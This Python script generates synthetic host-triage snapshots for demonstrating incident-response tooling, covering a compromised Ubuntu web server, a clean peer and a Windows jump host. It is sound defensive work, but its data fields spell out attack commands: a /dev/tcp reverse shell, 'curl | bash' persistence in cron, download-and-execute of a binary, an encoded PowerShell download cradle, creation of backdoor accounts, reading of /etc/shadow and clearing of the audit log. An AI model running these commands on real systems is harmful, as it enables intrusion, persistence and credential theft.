#!/usr/bin/env python3
"""
Realistic 3-Host Enterprise Intrusion Triage Fleet Generator for BloodDog.
Generates realistic Linux (compromised + clean baseline peer) and Windows jump host
triage snapshots matching BloodDog Triage Schema v1.0, sharing AD identities/IPs
with the demo AD snapshot (CORP.LOCAL) for realistic cross-evidence IR demos.
"""

from __future__ import annotations

import base64
import json
import sys
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any


def _iso_ago(minutes: int = 0, hours: int = 0, days: int = 0) -> str:
    dt = datetime.now(timezone.utc) - timedelta(days=days, hours=hours, minutes=minutes)
    return dt.isoformat().replace("+00:00", "Z")


def _ps_encode_utf16le(cmd: str) -> str:
    return base64.b64encode(cmd.encode("utf-16le")).decode("ascii")


def generate_demo_triage_fleet() -> list[dict[str, Any]]:
    now_iso = _iso_ago(0)

    # ------------------------------------------------------------------
    # Host 1: web-prod-01 (Ubuntu Linux — Compromised via Web App RCE!)
    # ------------------------------------------------------------------
    web_prod_01: dict[str, Any] = {
        "schemaVersion": "1.0",
        "kind": "host_triage",
        "metadata": {
            "tool": "BloodDog-Triage",
            "collectedAt": now_iso,
            "os": "linux",
            "osVersion": "Ubuntu 22.04.4 LTS",
            "kernel": "5.15.0-112-generic",
            "hostname": "web-prod-01",
            "domain": "corp.local",
            "ips": ["10.10.20.15"],
            "currentUser": "root",
            "isElevated": True,
            "uptime": "up 48 days, 6 hours",
            "timezone": "UTC",
            "warnings": [],
        },
        "processes": [
            {"pid": 1, "ppid": 0, "user": "root", "name": "systemd", "exe": "/lib/systemd/systemd", "deleted": False, "cmdline": "/sbin/init", "startTime": _iso_ago(days=48), "cpu": 0.1, "mem": 0.2, "cwd": "/"},
            {"pid": 612, "ppid": 1, "user": "root", "name": "sshd", "exe": "/usr/sbin/sshd", "deleted": False, "cmdline": "sshd: /usr/sbin/sshd -D", "startTime": _iso_ago(days=48), "cpu": 0.0, "mem": 0.1, "cwd": "/"},
            {"pid": 824, "ppid": 1, "user": "root", "name": "cron", "exe": "/usr/sbin/cron", "deleted": False, "cmdline": "/usr/sbin/cron -f", "startTime": _iso_ago(days=48), "cpu": 0.0, "mem": 0.1, "cwd": "/"},
            {"pid": 1020, "ppid": 1, "user": "root", "name": "nginx", "exe": "/usr/sbin/nginx", "deleted": False, "cmdline": "nginx: master process /usr/sbin/nginx -g daemon on;", "startTime": _iso_ago(days=12), "cpu": 0.2, "mem": 0.4, "cwd": "/"},
            {"pid": 1025, "ppid": 1020, "user": "www-data", "name": "nginx", "exe": "/usr/sbin/nginx", "deleted": False, "cmdline": "nginx: worker process", "startTime": _iso_ago(days=12), "cpu": 1.1, "mem": 0.9, "cwd": "/var/www/html"},
            {"pid": 1180, "ppid": 1, "user": "www-data", "name": "php-fpm8.1", "exe": "/usr/sbin/php-fpm8.1", "deleted": False, "cmdline": "php-fpm: pool www", "startTime": _iso_ago(days=12), "cpu": 0.8, "mem": 1.4, "cwd": "/var/www/html"},
            # Suspicious Webshell -> bash -> reverse shell & memory-resident deleted binary!
            {"pid": 24810, "ppid": 1180, "user": "www-data", "name": "sh", "exe": "/usr/bin/dash", "deleted": False, "cmdline": "sh -c bash -i >& /dev/tcp/198.51.100.23/4444 0>&1", "startTime": _iso_ago(minutes=95), "cpu": 0.3, "mem": 0.1, "cwd": "/var/www/html/uploads"},
            {"pid": 24814, "ppid": 24810, "user": "www-data", "name": "bash", "exe": "/usr/bin/bash", "deleted": False, "cmdline": "bash -i", "startTime": _iso_ago(minutes=95), "cpu": 0.4, "mem": 0.2, "cwd": "/tmp"},
            {"pid": 24902, "ppid": 24814, "user": "www-data", "name": "kworker-u8", "exe": "/tmp/.kworker (deleted)", "deleted": True, "cmdline": "/tmp/.kworker -c 198.51.100.23:8443 --daemon", "startTime": _iso_ago(minutes=88), "cpu": 4.7, "mem": 1.8, "cwd": "/tmp"},
            {"pid": 25104, "ppid": 24814, "user": "www-data", "name": "python3", "exe": "/usr/bin/python3.10", "deleted": False, "cmdline": "python3 -c import socket,subprocess;s=socket.socket();s.connect(('10.10.20.50',445))", "startTime": _iso_ago(minutes=42), "cpu": 0.6, "mem": 0.5, "cwd": "/dev/shm"},
            {"pid": 1410, "ppid": 1, "user": "node_exporter", "name": "node_exporter", "exe": "/usr/local/bin/node_exporter", "deleted": False, "cmdline": "/usr/local/bin/node_exporter --web.listen-address=:9100", "startTime": _iso_ago(days=48), "cpu": 0.3, "mem": 0.3, "cwd": "/"},
        ],
        "connections": [
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 80, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1020, "processName": "nginx"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 443, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1020, "processName": "nginx"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 22, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 612, "processName": "sshd"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 9100, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1410, "processName": "node_exporter"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.15", "localPort": 52184, "remoteIp": "198.51.100.23", "remotePort": 4444, "pid": 24814, "processName": "bash"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.15", "localPort": 53012, "remoteIp": "198.51.100.23", "remotePort": 8443, "pid": 24902, "processName": "kworker-u8"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.15", "localPort": 49112, "remoteIp": "10.10.20.50", "remotePort": 445, "pid": 25104, "processName": "python3"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.15", "localPort": 41908, "remoteIp": "10.10.10.10", "remotePort": 389, "pid": 25104, "processName": "python3"},
        ],
        "persistence": [
            {"id": "p_1", "category": "systemd", "name": "node_exporter.service", "path": "/etc/systemd/system/node_exporter.service", "command": "/usr/local/bin/node_exporter --web.listen-address=:9100", "user": "node_exporter", "enabled": True, "modifiedAt": _iso_ago(days=120)},
            {"id": "p_2", "category": "cron", "name": "cron:www-data", "path": "/var/spool/cron/crontabs/www-data", "command": "*/5 * * * * curl -fsSL http://198.51.100.23/stage.sh | bash", "user": "www-data", "enabled": True, "modifiedAt": _iso_ago(minutes=80)},
            {"id": "p_3", "category": "ssh_key", "name": "ssh_key:root", "path": "/root/.ssh/authorized_keys", "command": "ssh-ed25519 AAAAC3NzaC1lZDI1... ops@corp.local", "user": "root", "enabled": True, "modifiedAt": _iso_ago(days=180)},
            {"id": "p_4", "category": "ssh_key", "name": "ssh_key:root (suspicious)", "path": "/root/.ssh/authorized_keys", "command": "ssh-rsa AAAAB3NzaC1yc2EA... backdoor@kali", "user": "root", "enabled": True, "modifiedAt": _iso_ago(minutes=62)},
            {"id": "p_5", "category": "preload", "name": "ld.so.preload", "path": "/etc/ld.so.preload", "command": "/dev/shm/.libhide.so", "user": "root", "enabled": True, "modifiedAt": _iso_ago(minutes=60)},
        ],
        "users": [
            {"username": "root", "uid": "0", "gid": "0", "shell": "/bin/bash", "home": "/root", "isPrivileged": True, "hasPassword": True, "groups": ["root"]},
            {"username": "opsadmin", "uid": "1000", "gid": "1000", "shell": "/bin/bash", "home": "/home/opsadmin", "isPrivileged": True, "hasPassword": True, "groups": ["opsadmin", "sudo"]},
            {"username": "svc_sync", "uid": "0", "gid": "0", "shell": "/bin/bash", "home": "/tmp", "isPrivileged": True, "hasPassword": True, "groups": ["root"]},
            {"username": "www-data", "uid": "33", "gid": "33", "shell": "/usr/sbin/nologin", "home": "/var/www", "isPrivileged": False, "hasPassword": False, "groups": ["www-data"]},
        ],
        "logins": [
            {"timestamp": _iso_ago(hours=3), "user": "opsadmin", "sourceIp": "10.10.5.12", "status": "success", "method": "ssh", "detail": "Accepted publickey for opsadmin"},
            {"timestamp": _iso_ago(minutes=70), "user": "root", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Failed password (1/12)"},
            {"timestamp": _iso_ago(minutes=69), "user": "root", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Failed password (2/12)"},
            {"timestamp": _iso_ago(minutes=68), "user": "admin", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Invalid user admin"},
            {"timestamp": _iso_ago(minutes=67), "user": "root", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Failed password (4/12)"},
            {"timestamp": _iso_ago(minutes=66), "user": "root", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Failed password (5/12)"},
            {"timestamp": _iso_ago(minutes=65), "user": "root", "sourceIp": "203.0.113.77", "status": "failed", "method": "ssh", "detail": "Failed password (6/12)"},
            {"timestamp": _iso_ago(minutes=61), "user": "root", "sourceIp": "198.51.100.23", "status": "success", "method": "ssh", "detail": "Accepted publickey (backdoor@kali)"},
        ],
        "commands": [
            {"timestamp": _iso_ago(minutes=92), "user": "www-data", "shell": "bash", "command": "curl -fsSL http://198.51.100.23/kworker -o /tmp/.kworker && chmod +x /tmp/.kworker && /tmp/.kworker -c 198.51.100.23:8443 --daemon &"},
            {"timestamp": _iso_ago(minutes=87), "user": "www-data", "shell": "bash", "command": "rm -f /tmp/.kworker"},
            {"timestamp": _iso_ago(minutes=64), "user": "root", "shell": "bash", "command": "useradd -o -u 0 -g 0 -d /tmp -s /bin/bash svc_sync"},
            {"timestamp": _iso_ago(minutes=55), "user": "root", "shell": "bash", "command": "cat /etc/shadow && history -c"},
        ],
        "suspiciousFiles": [
            {"path": "/dev/shm/.libhide.so", "size": 68412, "mode": "-rwxr-xr-x", "owner": "root", "modifiedAt": _iso_ago(minutes=60), "reason": "Hidden shared object in /dev/shm"},
            {"path": "/var/www/html/uploads/cache_img.php", "size": 2148, "mode": "-rw-r--r--", "owner": "www-data", "modifiedAt": _iso_ago(minutes=97), "reason": "Recently modified PHP script in uploads dir"},
            {"path": "/tmp/net_scan.py", "size": 9412, "mode": "-rwxr-xr-x", "owner": "www-data", "modifiedAt": _iso_ago(minutes=45), "reason": "Executable Python script in /tmp"},
        ],
        "events": [
            {"timestamp": _iso_ago(minutes=64), "source": "auth.log", "eventId": "USERADD", "level": "critical", "user": "svc_sync", "sourceIp": "", "summary": "new user: name=svc_sync, UID=0, GID=0, home=/tmp", "detail": "useradd[24988]: new user: name=svc_sync, UID=0, GID=0, home=/tmp, shell=/bin/bash"},
            {"timestamp": _iso_ago(minutes=61), "source": "auth.log", "eventId": "SSH/ACCEPTED", "level": "warning", "user": "root", "sourceIp": "198.51.100.23", "summary": "Accepted publickey for root from 198.51.100.23", "detail": "sshd[25012]: Accepted publickey for root from 198.51.100.23 port 44182 ssh2"},
        ],
    }

    # ------------------------------------------------------------------
    # Host 2: app-prod-02 (Ubuntu Linux — Clean Peer Server for Fleet Stacking!)
    # ------------------------------------------------------------------
    app_prod_02: dict[str, Any] = {
        "schemaVersion": "1.0",
        "kind": "host_triage",
        "metadata": {
            "tool": "BloodDog-Triage",
            "collectedAt": now_iso,
            "os": "linux",
            "osVersion": "Ubuntu 22.04.4 LTS",
            "kernel": "5.15.0-112-generic",
            "hostname": "app-prod-02",
            "domain": "corp.local",
            "ips": ["10.10.20.16"],
            "currentUser": "root",
            "isElevated": True,
            "uptime": "up 48 days, 6 hours",
            "timezone": "UTC",
            "warnings": [],
        },
        "processes": [
            {"pid": 1, "ppid": 0, "user": "root", "name": "systemd", "exe": "/lib/systemd/systemd", "deleted": False, "cmdline": "/sbin/init", "startTime": _iso_ago(days=48), "cpu": 0.1, "mem": 0.2, "cwd": "/"},
            {"pid": 604, "ppid": 1, "user": "root", "name": "sshd", "exe": "/usr/sbin/sshd", "deleted": False, "cmdline": "sshd: /usr/sbin/sshd -D", "startTime": _iso_ago(days=48), "cpu": 0.0, "mem": 0.1, "cwd": "/"},
            {"pid": 810, "ppid": 1, "user": "root", "name": "cron", "exe": "/usr/sbin/cron", "deleted": False, "cmdline": "/usr/sbin/cron -f", "startTime": _iso_ago(days=48), "cpu": 0.0, "mem": 0.1, "cwd": "/"},
            {"pid": 1002, "ppid": 1, "user": "root", "name": "nginx", "exe": "/usr/sbin/nginx", "deleted": False, "cmdline": "nginx: master process /usr/sbin/nginx -g daemon on;", "startTime": _iso_ago(days=20), "cpu": 0.2, "mem": 0.4, "cwd": "/"},
            {"pid": 1008, "ppid": 1002, "user": "www-data", "name": "nginx", "exe": "/usr/sbin/nginx", "deleted": False, "cmdline": "nginx: worker process", "startTime": _iso_ago(days=20), "cpu": 0.7, "mem": 0.8, "cwd": "/var/www/html"},
            {"pid": 1150, "ppid": 1, "user": "www-data", "name": "php-fpm8.1", "exe": "/usr/sbin/php-fpm8.1", "deleted": False, "cmdline": "php-fpm: pool www", "startTime": _iso_ago(days=20), "cpu": 0.6, "mem": 1.2, "cwd": "/var/www/html"},
            {"pid": 1390, "ppid": 1, "user": "node_exporter", "name": "node_exporter", "exe": "/usr/local/bin/node_exporter", "deleted": False, "cmdline": "/usr/local/bin/node_exporter --web.listen-address=:9100", "startTime": _iso_ago(days=48), "cpu": 0.2, "mem": 0.3, "cwd": "/"},
        ],
        "connections": [
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 80, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1002, "processName": "nginx"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 443, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1002, "processName": "nginx"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 22, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 604, "processName": "sshd"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 9100, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1390, "processName": "node_exporter"},
        ],
        "persistence": [
            {"id": "p_1", "category": "systemd", "name": "node_exporter.service", "path": "/etc/systemd/system/node_exporter.service", "command": "/usr/local/bin/node_exporter --web.listen-address=:9100", "user": "node_exporter", "enabled": True, "modifiedAt": _iso_ago(days=120)},
            {"id": "p_2", "category": "ssh_key", "name": "ssh_key:root", "path": "/root/.ssh/authorized_keys", "command": "ssh-ed25519 AAAAC3NzaC1lZDI1... ops@corp.local", "user": "root", "enabled": True, "modifiedAt": _iso_ago(days=180)},
        ],
        "users": [
            {"username": "root", "uid": "0", "gid": "0", "shell": "/bin/bash", "home": "/root", "isPrivileged": True, "hasPassword": True, "groups": ["root"]},
            {"username": "opsadmin", "uid": "1000", "gid": "1000", "shell": "/bin/bash", "home": "/home/opsadmin", "isPrivileged": True, "hasPassword": True, "groups": ["opsadmin", "sudo"]},
            {"username": "www-data", "uid": "33", "gid": "33", "shell": "/usr/sbin/nologin", "home": "/var/www", "isPrivileged": False, "hasPassword": False, "groups": ["www-data"]},
        ],
        "logins": [
            {"timestamp": _iso_ago(hours=5), "user": "opsadmin", "sourceIp": "10.10.5.12", "status": "success", "method": "ssh", "detail": "Accepted publickey for opsadmin"},
        ],
        "commands": [
            {"timestamp": _iso_ago(hours=5), "user": "opsadmin", "shell": "bash", "command": "systemctl status nginx"},
        ],
        "suspiciousFiles": [],
        "events": [],
    }

    # ------------------------------------------------------------------
    # Host 3: WIN-JUMP-01 (Windows Server 2019 — Lateral Pivot from web-prod-01!)
    # ------------------------------------------------------------------
    encoded_ps = _ps_encode_utf16le(
        "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23:8080/update.ps1')"
    )
    win_jump_01: dict[str, Any] = {
        "schemaVersion": "1.0",
        "kind": "host_triage",
        "metadata": {
            "tool": "BloodDog-Triage",
            "collectedAt": now_iso,
            "os": "windows",
            "osVersion": "Microsoft Windows Server 2019 Standard",
            "kernel": "10.0.17763",
            "hostname": "WIN-JUMP-01",
            "domain": "CORP.LOCAL",
            "ips": ["10.10.20.50"],
            "currentUser": "CORP\\adm_zhangwei",
            "isElevated": True,
            "uptime": "up 21d 14h 10m",
            "timezone": "China Standard Time",
            "warnings": [],
        },
        "processes": [
            {"pid": 4, "ppid": 0, "user": "NT AUTHORITY\\SYSTEM", "name": "System", "exe": "", "deleted": False, "cmdline": "System", "startTime": _iso_ago(days=21), "cpu": 0.1, "mem": 12.4, "cwd": ""},
            {"pid": 640, "ppid": 4, "user": "NT AUTHORITY\\SYSTEM", "name": "services.exe", "exe": "C:\\Windows\\System32\\services.exe", "deleted": False, "cmdline": "C:\\Windows\\system32\\services.exe", "startTime": _iso_ago(days=21), "cpu": 0.2, "mem": 18.2, "cwd": ""},
            {"pid": 656, "ppid": 4, "user": "NT AUTHORITY\\SYSTEM", "name": "lsass.exe", "exe": "C:\\Windows\\System32\\lsass.exe", "deleted": False, "cmdline": "C:\\Windows\\system32\\lsass.exe", "startTime": _iso_ago(days=21), "cpu": 0.3, "mem": 34.0, "cwd": ""},
            {"pid": 1420, "ppid": 640, "user": "NT AUTHORITY\\SYSTEM", "name": "svchost.exe", "exe": "C:\\Windows\\System32\\svchost.exe", "deleted": False, "cmdline": "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule", "startTime": _iso_ago(days=21), "cpu": 0.2, "mem": 41.5, "cwd": ""},
            {"pid": 4812, "ppid": 1420, "user": "CORP\\svc_jenkins_cd", "name": "cmd.exe", "exe": "C:\\Windows\\System32\\cmd.exe", "deleted": False, "cmdline": "cmd.exe /c powershell.exe -NoP -NonI -W Hidden -enc " + encoded_ps, "startTime": _iso_ago(minutes=34), "cpu": 0.1, "mem": 4.2, "cwd": "C:\\Users\\Public"},
            {"pid": 4828, "ppid": 4812, "user": "CORP\\svc_jenkins_cd", "name": "powershell.exe", "exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "deleted": False, "cmdline": "powershell.exe -NoP -NonI -W Hidden -enc " + encoded_ps, "startTime": _iso_ago(minutes=34), "cpu": 1.9, "mem": 68.4, "cwd": "C:\\Users\\Public"},
            {"pid": 5104, "ppid": 4828, "user": "CORP\\svc_jenkins_cd", "name": "svc_upd.exe", "exe": "C:\\Users\\Public\\svc_upd.exe", "deleted": False, "cmdline": "C:\\Users\\Public\\svc_upd.exe --relay 198.51.100.23:8443", "startTime": _iso_ago(minutes=28), "cpu": 2.4, "mem": 26.8, "cwd": "C:\\Users\\Public"},
        ],
        "connections": [
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 3389, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 1420, "processName": "svchost.exe"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 445, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 4, "processName": "System"},
            {"proto": "tcp", "state": "LISTEN", "localIp": "0.0.0.0", "localPort": 5985, "remoteIp": "0.0.0.0", "remotePort": 0, "pid": 4, "processName": "System"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.50", "localPort": 54912, "remoteIp": "198.51.100.23", "remotePort": 8443, "pid": 5104, "processName": "svc_upd.exe"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.50", "localPort": 54988, "remoteIp": "10.10.10.10", "remotePort": 88, "pid": 4828, "processName": "powershell.exe"},
            {"proto": "tcp", "state": "ESTABLISHED", "localIp": "10.10.20.50", "localPort": 445, "remoteIp": "10.10.20.15", "remotePort": 49112, "pid": 4, "processName": "System"},
        ],
        "persistence": [
            {"id": "p_1", "category": "scheduled_task", "name": "MicrosoftEdgeTelemetrySync", "path": "\\MicrosoftEdgeTelemetrySync", "command": "powershell.exe -W Hidden -enc " + encoded_ps, "user": "NT AUTHORITY\\SYSTEM", "enabled": True, "modifiedAt": _iso_ago(minutes=30)},
            {"id": "p_2", "category": "registry_run", "name": "SecurityHealthAgent", "path": "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "command": "C:\\Users\\Public\\svc_upd.exe --relay 198.51.100.23:8443", "user": "SYSTEM", "enabled": True, "modifiedAt": _iso_ago(minutes=27)},
            {"id": "p_3", "category": "wmi", "name": "SCM_Event_Consumer", "path": "root\\subscription:CommandLineEventConsumer", "command": "cmd.exe /c C:\\Users\\Public\\svc_upd.exe", "user": "SYSTEM", "enabled": True, "modifiedAt": _iso_ago(minutes=22)},
        ],
        "users": [
            {"username": "Administrator", "uid": "S-1-5-21-998877-500", "gid": "", "shell": "Enabled", "home": "", "isPrivileged": True, "hasPassword": True, "groups": ["Administrators"]},
            {"username": "support_bak", "uid": "S-1-5-21-998877-1009", "gid": "", "shell": "Enabled", "home": "", "isPrivileged": True, "hasPassword": True, "groups": ["Administrators", "Remote Desktop Users"]},
        ],
        "logins": [
            {"timestamp": _iso_ago(minutes=41), "user": "svc_jenkins_cd", "sourceIp": "10.10.20.15", "status": "success", "method": "network", "detail": "LogonType=3 (SMB Lateral Movement from web-prod-01)"},
            {"timestamp": _iso_ago(minutes=36), "user": "wangqiang", "sourceIp": "10.10.20.15", "status": "failed", "method": "rdp", "detail": "LogonType=10 Bad password"},
            {"timestamp": _iso_ago(minutes=35), "user": "svc_jenkins_cd", "sourceIp": "10.10.20.15", "status": "success", "method": "rdp", "detail": "LogonType=10 RDP session established"},
        ],
        "commands": [
            {"timestamp": _iso_ago(minutes=33), "user": "svc_jenkins_cd", "shell": "powershell", "command": "net user support_bak P@ss2026! /add && net localgroup Administrators support_bak /add"},
            {"timestamp": _iso_ago(minutes=20), "user": "svc_jenkins_cd", "shell": "powershell", "command": "wevtutil cl Security"},
        ],
        "suspiciousFiles": [
            {"path": "C:\\Users\\Public\\svc_upd.exe", "size": 319488, "mode": "Archive, Hidden", "owner": "CORP\\svc_jenkins_cd", "modifiedAt": _iso_ago(minutes=29), "reason": "Recent executable in C:\\Users\\Public"},
            {"path": "C:\\Windows\\Temp\\ad_dump.zip", "size": 2457600, "mode": "Archive", "owner": "CORP\\svc_jenkins_cd", "modifiedAt": _iso_ago(minutes=18), "reason": "Recent archive in C:\\Windows\\Temp"},
        ],
        "events": [
            {"timestamp": _iso_ago(minutes=33), "source": "Security", "eventId": "4720", "level": "critical", "user": "support_bak", "sourceIp": "10.10.20.15", "summary": "A user account was created: support_bak", "detail": "Subject: CORP\\svc_jenkins_cd created local account support_bak"},
            {"timestamp": _iso_ago(minutes=33), "source": "Security", "eventId": "4732", "level": "critical", "user": "support_bak", "sourceIp": "10.10.20.15", "summary": "A member was added to a security-enabled local group: Administrators", "detail": "support_bak added to BUILTIN\\Administrators"},
            {"timestamp": _iso_ago(minutes=30), "source": "Security", "eventId": "4698", "level": "critical", "user": "svc_jenkins_cd", "sourceIp": "", "summary": "A scheduled task was created: \\MicrosoftEdgeTelemetrySync", "detail": "Executes hidden PowerShell encoded command"},
            {"timestamp": _iso_ago(minutes=28), "source": "System", "eventId": "7045", "level": "critical", "user": "SYSTEM", "sourceIp": "", "summary": "A service was installed in the system: WinDefendSync", "detail": "Service File Name: C:\\Users\\Public\\svc_upd.exe"},
            {"timestamp": _iso_ago(minutes=20), "source": "Security", "eventId": "1102", "level": "critical", "user": "svc_jenkins_cd", "sourceIp": "", "summary": "The audit log was cleared", "detail": "Security event log cleared by CORP\\svc_jenkins_cd (wevtutil cl Security)"},
        ],
    }

    return [web_prod_01, app_prod_02, win_jump_01]


def main() -> int:
    out_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("demoTriageFleet.json")
    fleet = generate_demo_triage_fleet()
    out_path.parent.mkdir(parents=True, exist_ok=True)
    if out_path.suffix == ".zip":
        with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("triage.json", json.dumps(fleet[0], ensure_ascii=False))
    else:
        out_path.write_text(json.dumps(fleet, ensure_ascii=False, indent=2), encoding="utf-8")
    print(f"Generated {len(fleet)} demo host triage snapshots -> {out_path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
